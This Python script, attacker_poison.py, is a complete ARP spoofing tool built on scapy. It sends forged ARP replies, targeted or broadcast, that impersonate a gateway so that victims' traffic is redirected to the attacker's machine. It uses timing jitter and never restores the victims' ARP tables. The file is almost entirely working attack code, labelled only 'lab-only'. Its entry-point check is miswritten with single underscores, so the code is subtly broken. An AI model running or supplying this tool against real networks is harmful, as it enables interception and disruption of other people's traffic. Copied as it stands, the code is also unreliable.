#!/usr/bin/env python3
# attacker_poison.py
import argparse
import time
import random
import json
import os
from datetime import datetime, timedelta

from scapy.all import sendp, sr1, ARP, Ether, conf, get_if_hwaddr

# -------- CONFIGURATION --------
MAC_CACHE_TTL = 300   # seconds to keep resolved victim MACs
DEFAULT_INTERVAL = 2.0
DEFAULT_COUNT = 1     # how many ARP replies per victim each round
LOGFILE = "attacker_poison.log"

# -------- helper functions --------
def log(msg):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{ts}] {msg}"
    print(line)
    try:
        with open(LOGFILE, "a") as f:
            f.write(line + "\n")
    except Exception:
        pass

def get_mac_for_ip(iface, ip, timeout=2):
    """
    Send an ARP who-has to learn the target MAC.
    Returns mac as 'aa:bb:cc:...' or None if not found.
    """
    try:
        pkt = sr1(ARP(op=1, pdst=ip), iface=iface, timeout=timeout, verbose=0)
        if pkt and pkt.haslayer(ARP):
            return pkt.hwsrc.lower()
    except Exception as e:
        log(f"get_mac_for_ip error for {ip}: {e}")
    return None

def poison_once_unicast(iface, src_mac, gateway_ip, victim_ip, victim_mac):
    """
    Send targeted ARP reply to victim_mac only (Ethernet dst = victim_mac).
    ARP: psrc = gateway_ip, hwsrc = src_mac, pdst = victim_ip, hwdst = victim_mac
    """
    ether = Ether(dst=victim_mac)
    arp = ARP(op=2, psrc=gateway_ip, pdst=victim_ip, hwsrc=src_mac, hwdst=victim_mac)
    pkt = ether/arp
    sendp(pkt, iface=iface, verbose=0)

def poison_once_broadcast(iface, src_mac, gateway_ip, count=1):
    """
    Send broadcast ARP reply claiming gateway_ip is at src_mac.
    Broadcast Ethernet destination so all hosts can hear it.
    """
    ether = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp = ARP(op=2, psrc=gateway_ip, pdst=gateway_ip, hwsrc=src_mac, hwdst="ff:ff:ff:ff:ff:ff")
    pkt = ether/arp
    for _ in range(count):
        sendp(pkt, iface=iface, verbose=0)

# -------- main --------
def main():
    parser = argparse.ArgumentParser(description="ARP spoofing tool (lab-only). Use responsibly.")
    parser.add_argument("--iface", required=True, help="Interface name (e.g., 'Wi-Fi' or 'Ethernet')")
    parser.add_argument("--gateway", required=True, help="Gateway IP to impersonate (e.g., 192.168.6.1)")
    parser.add_argument("--victim", action="append", help="Victim IP(s). Use multiple --victim flags.")
    parser.add_argument("--interval", type=float, default=DEFAULT_INTERVAL, help="Seconds between rounds")
    parser.add_argument("--count", type=int, default=DEFAULT_COUNT, help="ARP replies per victim per round")
    parser.add_argument("--mode", choices=["targeted", "broadcast"], default="targeted",
                        help="Mode: targeted (unicast to victims) or broadcast (gratuitous broadcast)")
    parser.add_argument("--jitter", type=float, default=0.4, help="Random jitter (seconds) added to interval")
    parser.add_argument("--cache-ttl", type=int, default=MAC_CACHE_TTL, help="Seconds to cache resolved MACs")
    parser.add_argument("--no-loop", action="store_true", help="Send one round and exit")
    args = parser.parse_args()

    conf.iface = args.iface
    try:
        mymac = get_if_hwaddr(args.iface)
    except Exception as e:
        log(f"Could not get iface MAC for {args.iface}: {e}")
        return

    log(f"Starting attacker_poison_modes on iface {args.iface}, attacker MAC {mymac}, mode={args.mode}")
    if args.victim:
        log(f"Victim list: {args.victim}")

    # Mac cache: ip -> (mac, expiry_datetime)
    mac_cache = {}

    try:
        round_no = 0
        while True:
            round_no += 1
            if args.mode == "targeted":
                if not args.victim:
                    log("No victims provided for targeted mode. Exiting.")
                    break

                for vip in args.victim:
                    # try cache
                    entry = mac_cache.get(vip)
                    now = datetime.now()
                    victim_mac = None
                    if entry and now < entry[1]:
                        victim_mac = entry[0]
                    else:
                        victim_mac = get_mac_for_ip(args.iface, vip, timeout=2)
                        if victim_mac:
                            mac_cache[vip] = (victim_mac, now + timedelta(seconds=args.cache_ttl))
                            log(f"Resolved {vip} -> {victim_mac} (cached {args.cache_ttl}s)")
                        else:
                            log(f"Could not resolve MAC for victim {vip}; skipping this victim this round.")
                            continue

                    # send specified number of replies to victim (unicast)
                    for i in range(args.count):
                        poison_once_unicast(args.iface, mymac, args.gateway, vip, victim_mac)
                        log(f"Sent UNICAST spoof [{round_no}.{i+1}] -> {vip} ({victim_mac}) claiming {args.gateway} is-at {mymac}")

            elif args.mode == "broadcast":
                # send broadcast gratuitous ARP(s); optionally victims list is ignored (or used just for logging)
                for i in range(args.count):
                    poison_once_broadcast(args.iface, mymac, args.gateway, count=1)
                    log(f"Sent BROADCAST spoof [{round_no}.{i+1}] claiming {args.gateway} is-at {mymac}")

            # exit after one round if requested
            if args.no_loop:
                log("Completed one round (--no-loop). Exiting.")
                break

            # sleep with small random jitter
            sleep_time = max(0.0, args.interval + random.uniform(0, args.jitter))
            time.sleep(sleep_time)

    except KeyboardInterrupt:
        log("Interrupted by user (Ctrl-C); stopping.")
    except Exception as e:
        log(f"Fatal error: {e}")

if _name_ == "_main_":
    main()